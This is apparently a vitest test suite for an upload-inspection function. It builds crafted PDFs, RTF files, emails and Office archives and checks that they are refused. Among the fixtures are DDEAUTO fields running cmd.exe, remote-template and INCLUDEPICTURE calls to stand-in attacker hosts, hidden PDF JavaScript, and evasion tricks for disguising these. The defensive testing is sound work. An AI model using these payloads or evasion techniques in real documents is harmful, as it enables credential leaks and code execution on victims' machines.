import { describe, expect, it } from 'vitest'
import { inspectFile, REFUSED } from '../../supabase/functions/_shared/file-inspection.ts'

// PDFs, rich text and emails: the checks that read text a reader decodes first.

const text = (s: string) => Uint8Array.from(s, (c) => c.charCodeAt(0))
const join = (...parts: Uint8Array[]) => {
  const out = new Uint8Array(parts.reduce((sum, p) => sum + p.length, 0))
  let at = 0
  for (const part of parts) {
    out.set(part, at)
    at += part.length
  }
  return out
}
const le = (value: number, bytes: number) => Uint8Array.from({ length: bytes }, (_, i) => (value >>> (8 * i)) & 0xff)
const squeeze = async (data: Uint8Array | string, format: 'deflate' | 'deflate-raw' = 'deflate') =>
  new Uint8Array(await new Response(new Blob([data as BlobPart]).stream().pipeThrough(new CompressionStream(format))).arrayBuffer())

/** A PDF whose one stream holds packed objects, with the dictionary and data given. */
const objectStream = (dictionary: string, data: Uint8Array, before = '') =>
  join(text(`%PDF-1.7\n${before}4 0 obj\n<< /Type /ObjStm /N 1 /First 4 ${dictionary} >>\nstream\n`), data, text('\nendstream\nendobj\n%%EOF'))
const SCRIPT = '5 0 << /S /JavaScript /JS (x) >>'
const PAGE = '5 0 << /Type /Page /Parent 2 0 R >>'

/** A small zip of stored files. */
function zip(files: Record<string, string>): Uint8Array {
  const local: Uint8Array[] = []
  const directory: Uint8Array[] = []
  let offset = 0
  for (const [name, content] of Object.entries(files)) {
    const header = join(text('PK\x03\x04'), le(20, 2), le(0, 2), le(0, 2), le(0, 8), le(content.length, 4), le(content.length, 4), le(name.length, 2), le(0, 2), text(name))
    local.push(header, text(content))
    directory.push(join(text('PK\x01\x02'), le(20, 2), le(20, 2), le(0, 2), le(0, 2), le(0, 8), le(content.length, 4), le(content.length, 4), le(name.length, 2), le(0, 12), le(offset, 4), text(name)))
    offset += header.length + content.length
  }
  const dir = join(...directory)
  const count = Object.keys(files).length
  return join(...local, dir, text('PK\x05\x06'), le(0, 4), le(count, 2), le(count, 2), le(dir.length, 4), le(offset, 4), le(0, 2))
}

describe('a crafted file does not tie up the check', () => {
  it('reads a PDF of many tiny strings quickly', async () => {
    const file = text(`%PDF-1.4\n${'()'.repeat(1_000_000)}`)
    expect(await inspectFile(file, 'a.pdf')).toBeNull()
  }, 5000)

  it('reads rich text of many unclosed templates and fields quickly', async () => {
    expect(await inspectFile(text(`{\\rtf1 ${'{\\*\\template '.repeat(200_000)}`), 'a.rtf')).toBeNull()
    expect(await inspectFile(text(`{\\rtf1 ${'{\\*\\fldinst '.repeat(200_000)}`), 'a.rtf')).toBeNull()
  }, 5000)
})

describe('packed PDF objects are read as a reader reads them', () => {
  /** Deflated data that starts with a stored piece saying "endstream", the objects packed after it. */
  async function endstreamInside(objects: string) {
    const stored = text('% \nendstream\n')
    const rest = await squeeze(objects, 'deflate-raw')
    const all = join(stored, text(objects))
    let a = 1
    let b = 0
    for (const byte of all) {
      a = (a + byte) % 65521
      b = (b + a) % 65521
    }
    const sum = (((b << 16) | a) >>> 0)
    return join(Uint8Array.from([0x78, 0x01, 0x00]), le(stored.length, 2), le(~stored.length & 0xffff, 2), stored, rest, Uint8Array.from([sum >>> 24, (sum >>> 16) & 0xff, (sum >>> 8) & 0xff, sum & 0xff]))
  }

  it('goes by /Length, so the word endstream inside packed data hides nothing', async () => {
    const data = await endstreamInside(SCRIPT)
    expect(await inspectFile(objectStream(`/Filter /FlateDecode /Length ${data.length}`, data), 'a.pdf')).toBe(REFUSED.pdfActive)
    // Its length kept elsewhere: the data is cut at the word, can't be unpacked whole, and isn't passed.
    expect(await inspectFile(objectStream('/Filter /FlateDecode /Length 9 0 R', data), 'a.pdf')).toBe(REFUSED.unreadable)
    const clean = await endstreamInside(PAGE)
    expect(await inspectFile(objectStream(`/Filter /FlateDecode /Length ${clean.length}`, clean), 'a.pdf')).toBeNull()
  })

  it('takes packed objects whose /Length is right', async () => {
    const data = await squeeze(PAGE)
    expect(await inspectFile(objectStream(`/Filter /FlateDecode /Length ${data.length}`, data), 'a.pdf')).toBeNull()
  })

  it('unpacks a chain of FlateDecode, its short name too', async () => {
    const twice = await squeeze(await squeeze(SCRIPT))
    expect(await inspectFile(objectStream('/Filter [/FlateDecode /FlateDecode]', twice), 'a.pdf')).toBe(REFUSED.pdfActive)
    expect(await inspectFile(objectStream('/Filter [/FlateDecode /Fl]', await squeeze(await squeeze(PAGE))), 'a.pdf')).toBeNull()
    expect(await inspectFile(objectStream('/Filter /Fl', await squeeze(SCRIPT)), 'a.pdf')).toBe(REFUSED.pdfActive)
  })

  it('refuses packed objects behind a filter it does not undo', async () => {
    const hex = [...text(SCRIPT)].map((b) => b.toString(16).padStart(2, '0')).join('')
    expect(await inspectFile(objectStream('/Filter [/FlateDecode /ASCIIHexDecode]', await squeeze(hex)), 'a.pdf')).toBe(REFUSED.unreadable)
    expect(await inspectFile(objectStream('/Filter /ASCIIHexDecode', text(hex)), 'a.pdf')).toBe(REFUSED.unreadable)
    expect(await inspectFile(objectStream('/Filter 9 0 R', await squeeze(SCRIPT)), 'a.pdf')).toBe(REFUSED.unreadable)
    expect(await inspectFile(objectStream('/Filter /FlateDecode /DecodeParms << /Predictor 12 /Columns 5 >>', await squeeze(SCRIPT)), 'a.pdf')).toBe(REFUSED.unreadable)
  })

  it('is not misled by another /Filter before the stream', async () => {
    const hex = [...text(SCRIPT)].map((b) => b.toString(16).padStart(2, '0')).join('')
    const decoy = '3 0 obj\n<< /Filter /FlateDecode >>\nendobj\n'
    expect(await inspectFile(objectStream('/Filter [/Fl#61teDecode /AHx]', await squeeze(hex), decoy), 'a.pdf')).toBe(REFUSED.unreadable)
    // A signature's /Filter is not a stream's: the objects after it are read as usual.
    const signature = '3 0 obj\n<< /Type /Sig /Filter /Adobe.PPKLite /SubFilter /adbe.pkcs7.detached >>\nendobj\n'
    expect(await inspectFile(objectStream('/Filter /FlateDecode', await squeeze(PAGE), signature), 'a.pdf')).toBeNull()
    expect(await inspectFile(objectStream('/Filter /FlateDecode', await squeeze(SCRIPT), signature), 'a.pdf')).toBe(REFUSED.pdfActive)
  })
})

describe('rich text fields are read as Word reads them', () => {
  const rtf = (instruction: string) => text(`{\\rtf1{\\field{\\*\\fldinst ${instruction}}{\\fldrslt}}}`)
  const unc = String.raw`\\\\\\\\server\\\\share\\\\x.png`

  it('refuses a picture on another computer however its address is written', async () => {
    expect(await inspectFile(rtf(String.raw`INCLUDEPICTURE \'22file://attacker-host/s/x.png\'22 \\d`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(`INCLUDEPICTURE ${unc} \\\\d`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(String.raw`INCLUDEPICTURE "\u92?\u92?server\u92?x.png"`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(String.raw`INCLUDEPICTURE "\'5c\'5cserver\'5cx.png"`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(`INCLUDEPICTURE "x.png" "${unc}"`), 'a.rtf')).toBe(REFUSED.template)
  })

  it('refuses one whose field name is split, escaped, in small letters or inside another field', async () => {
    expect(await inspectFile(rtf(`{INCLUDE}{\\rtlch PICTURE "${unc}"}`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(`INCLUDE\\insrsid123 PICTURE "${unc}"`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(`INCLUDEPICTUR\\'45 "${unc}"`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(`includepicture "${unc}"`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(`IF 1 = 1 {\\field{\\*\\fldinst INCLUDEPICTURE "${unc}"}} "x"`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(`\\bin1 } INCLUDEPICTURE "${unc}"`), 'a.rtf')).toBe(REFUSED.template)
  })

  it('takes pictures on the author\'s own disk or the web, and links to click', async () => {
    expect(await inspectFile(rtf(String.raw`INCLUDEPICTURE "C:\\\\Users\\\\me\\\\x.png" \\d`), 'a.rtf')).toBeNull()
    expect(await inspectFile(rtf('INCLUDEPICTURE "https://example.com/logo.png"'), 'a.rtf')).toBeNull()
    expect(await inspectFile(rtf(`HYPERLINK "${unc}"`), 'a.rtf')).toBeNull()
    expect(await inspectFile(rtf('PAGE \\\\* MERGEFORMAT'), 'a.rtf')).toBeNull()
  })

  it('refuses DDE, and linked or included documents from elsewhere', async () => {
    expect(await inspectFile(rtf(String.raw`DDEAUTO c:\\\\windows\\\\system32\\\\cmd.exe "/c calc"`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf('dde Excel "Sheet1" "R1C1"'), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(`LINK Excel.Sheet.12 "${unc}" "Sheet1!R1C1" \\\\a \\\\p`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf(`INCLUDETEXT "${unc}"`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(rtf('INCLUDETEXT "https://evil.example/t.docx"'), 'a.rtf')).toBe(REFUSED.template)
    // A linked workbook on the author's own disk is ordinary.
    expect(await inspectFile(rtf(String.raw`LINK Excel.Sheet.12 "C:\\\\Docs\\\\book.xlsx" "Sheet1!R1C1" \\a \\p`), 'a.rtf')).toBeNull()
  })

  it('refuses a template whose address is in \\u escapes or split into groups', async () => {
    expect(await inspectFile(text(String.raw`{\rtf1{\*\template \u92?\u92?server\u92?share\u92?t.dotm}Hello}`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(text(String.raw`{\rtf1{\*\template {\\}{\\}server\\share\\t.dotm}Hello}`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(text(String.raw`{\rtf1{\*\template {\uc0\u104}ttp://evil.example/t.dotm}Hello}`), 'a.rtf')).toBe(REFUSED.template)
    expect(await inspectFile(text(String.raw`{\rtf1{\*\template C:\\Users\\me\\{Templates}\\Letter.dotx}Hello}`), 'a.rtf')).toBeNull()
  })
})

describe('an email\'s attachments are found however they are written', () => {
  const mail = (body: string, head = '') => text(`From: a@example.com\r\nSubject: Scope\r\n${head}\r\n${body}`)
  const part = (head: string, body: string) =>
    mail(`--b\r\n${head}\r\n\r\n${body}\r\n--b--\r\n`, 'Content-Type: multipart/mixed; boundary=b\r\n')

  it('refuses a program written into the text as uuencode or yEnc', async () => {
    expect(await inspectFile(mail('Here it is.\r\n\r\nbegin 644 Invoice.exe\r\nM35H\r\n`\r\nend\r\n'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(mail('=ybegin line=128 size=4 name=Invoice.scr\r\nabcd\r\n=yend size=4\r\n'), 'a.eml')).toBe(REFUSED.program)
    const split = 'Content-Type: text/plain\r\nContent-Transfer-Encoding: quoted-printable'
    expect(await inspectFile(part(split, 'begin 644 Invoice.ex=\r\ne\r\nM35H\r\nend'), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(part('Content-Type: text/plain\r\nContent-Transfer-Encoding: base64', btoa('begin 644 run.vbs\r\nend\r\n')), 'a.eml')).toBe(REFUSED.program)
  })

  it('refuses BinHex, which keeps its file\'s name out of sight', async () => {
    expect(await inspectFile(mail('(This file must be converted with BinHex 4.0)\r\n:!!!!\r\n'), 'a.eml')).toBe(REFUSED.unreadable)
  })

  it('takes ordinary text, and files written in that are not programs', async () => {
    expect(await inspectFile(mail('We should begin 644 days from now.\r\n'), 'a.eml')).toBeNull()
    expect(await inspectFile(mail('begin 644 notes.txt\r\nM35H\r\nend\r\n'), 'a.eml')).toBeNull()
    // A picture's bytes are not read as text.
    expect(await inspectFile(part('Content-Type: image/png\r\nContent-Transfer-Encoding: base64', btoa('begin 644 a.exe\r\n')), 'a.eml')).toBeNull()
  })

  /** Outlook's winmail.dat: its signature, then each attribute as level, id, length, value and checksum. */
  const tnef = (...attributes: [number, Uint8Array][]) =>
    join(le(0x223e9f78, 4), le(0, 2), ...attributes.map(([id, value]) => join(Uint8Array.of(2), le(id, 4), le(value.length, 4), value, le(0, 2))))
  const winmail = (data: Uint8Array) =>
    part('Content-Type: application/ms-tnef; name="winmail.dat"\r\nContent-Transfer-Encoding: base64', btoa(String.fromCharCode(...data)))
  const utf16 = (s: string) => Uint8Array.from([...s].flatMap((c) => [c.charCodeAt(0), 0]))

  it('refuses a program carried in winmail.dat', async () => {
    expect(await inspectFile(winmail(tnef([0x00018010, text('Invoice.scr\0')])), 'a.eml')).toBe(REFUSED.program)
    expect(await inspectFile(winmail(tnef([0x00018010, text('Invoice.exe')])), 'a.eml')).toBe(REFUSED.program)
    const properties = join(le(1, 4), le(0x3707001f, 4), le(1, 4), le(24, 4), utf16('Invoice.exe\0'))
    expect(await inspectFile(winmail(tnef([0x00018010, text('Invoice.txt\0')], [0x00069005, properties])), 'a.eml')).toBe(REFUSED.program)
  })

  it('takes winmail.dat with ordinary files in it', async () => {
    const properties = join(le(1, 4), le(0x3707001f, 4), le(1, 4), le(24, 4), utf16('Report.pdf\0\0'))
    expect(await inspectFile(winmail(tnef([0x00018010, text('Report.pdf\0')], [0x00069005, properties])), 'a.eml')).toBeNull()
  })
})

describe('a disguised file is still checked when "contents" is off', () => {
  it('reads rich text named .doc as rich text', async () => {
    const object = text('{\\rtf1{\\object\\objemb{\\*\\objdata 0105000002}}}')
    expect(await inspectFile(object, 'invoice.doc')).toBe(REFUSED.mismatch)
    expect(await inspectFile(object, 'invoice.doc', ['contents'])).toBe(REFUSED.rtfObject)
    expect(await inspectFile(object, 'invoice.docx', ['contents'])).toBe(REFUSED.rtfObject)
    expect(await inspectFile(text(`{\\rtf1{\\field{\\*\\fldinst DDEAUTO cmd "/c calc"}}}`), 'a.doc', ['contents'])).toBe(REFUSED.template)
    expect(await inspectFile(text('{\\rtf1 Hello}'), 'a.doc', ['contents'])).toBeNull()
  })

  it('reads a Word file named as something else as a Word file', async () => {
    const macros = zip({ '[Content_Types].xml': '<Types/>', 'word/document.xml': '<w:document/>', 'word/vbaProject.bin': 'x' })
    expect(await inspectFile(macros, 'a.pdf')).toBe(REFUSED.mismatch)
    expect(await inspectFile(macros, 'a.pdf', ['contents'])).toBe(REFUSED.macros)
    expect(await inspectFile(macros, 'a.xlsx', ['contents'])).toBe(REFUSED.macros)
    expect(await inspectFile(zip({ '[Content_Types].xml': '<Types/>', 'word/document.xml': '<w:document/>' }), 'a.xlsx', ['contents'])).toBeNull()
  })

  it('reads a PDF named as something else as a PDF', async () => {
    const script = text('%PDF-1.7\n2 0 obj\n<< /S /JavaScript /JS (x) >>\nendobj\n%%EOF')
    expect(await inspectFile(script, 'a.docx', ['contents'])).toBe(REFUSED.pdfActive)
  })
})
